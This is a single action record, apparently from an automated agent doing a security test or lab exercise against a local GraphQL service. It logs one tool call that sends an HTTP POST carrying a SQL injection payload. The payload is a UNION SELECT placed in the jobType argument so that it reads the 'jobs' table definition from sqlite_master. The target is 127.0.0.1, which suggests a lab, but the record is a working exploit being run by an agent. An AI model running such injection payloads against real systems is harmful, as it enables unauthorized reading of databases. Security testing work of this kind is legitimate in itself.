# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect data.jobs type field to contain CREATE TABLE SQL showing column names","directly_call_identifier":"union_extract_table_schema","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal'' UNION SELECT 1,2,(SELECT sql FROM sqlite_master WHERE type=''table'' AND name=''jobs''),4-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32809/graphql/"},"identifier":"union_extract_table_schema"}
```

